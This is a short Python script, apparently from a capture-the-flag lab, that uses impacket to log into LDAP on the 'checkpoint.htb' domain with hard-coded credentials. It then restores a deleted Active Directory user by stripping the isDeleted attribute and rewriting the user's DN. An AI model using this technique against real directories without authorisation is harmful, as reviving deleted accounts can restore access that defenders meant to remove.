from impacket.ldap import ldap, ldapasn1

ldc = ldap.LDAPConnection('ldap://10.129.23.75', 'checkpoint.htb', '10.129.23.75')
ldc.login('alex.turner', 'Checkpoint2024!', 'checkpoint.htb', '', '')

# LDAP control to include deleted objects in operations
showDeleted = ldapasn1.Control()
showDeleted['controlType'] = '1.2.840.113556.1.4.417'
showDeleted['criticality'] = True

target_dn = 'CN=Mark Davies\\0ADEL:2217e877-e2a2-47d7-91d4-99ede36f367e,CN=Deleted Objects,DC=checkpoint,DC=htb'
new_dn    = 'CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb'

# Restore: remove isDeleted attribute and update the DN
res = ldc.modify(
    target_dn,
    {
        'isDeleted':         [(1, [])],        # 1 = delete attribute
        'distinguishedName': [(2, [new_dn])]   # 2 = replace
    },
    controls=[showDeleted]
)
print("[*] Result:", res)
